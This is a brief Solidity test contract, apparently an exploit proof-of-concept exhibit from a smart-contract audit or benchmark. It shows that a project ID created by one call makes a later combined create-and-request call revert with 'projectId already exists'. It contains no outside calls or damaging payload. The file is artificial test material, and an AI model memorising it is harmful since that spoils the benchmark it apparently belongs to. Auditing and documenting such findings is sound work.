// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_110_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xB0B);
        _victim(user);
        _attacker(user);

        vm.startPrank(user);
        bytes32 pid = blueprint.createProjectID();
        vm.expectRevert("projectId already exists");
        blueprint.createProjectIDAndDeploymentRequest(pid, "base64Proposal", "serverURL");
        vm.stopPrank();
    }
}
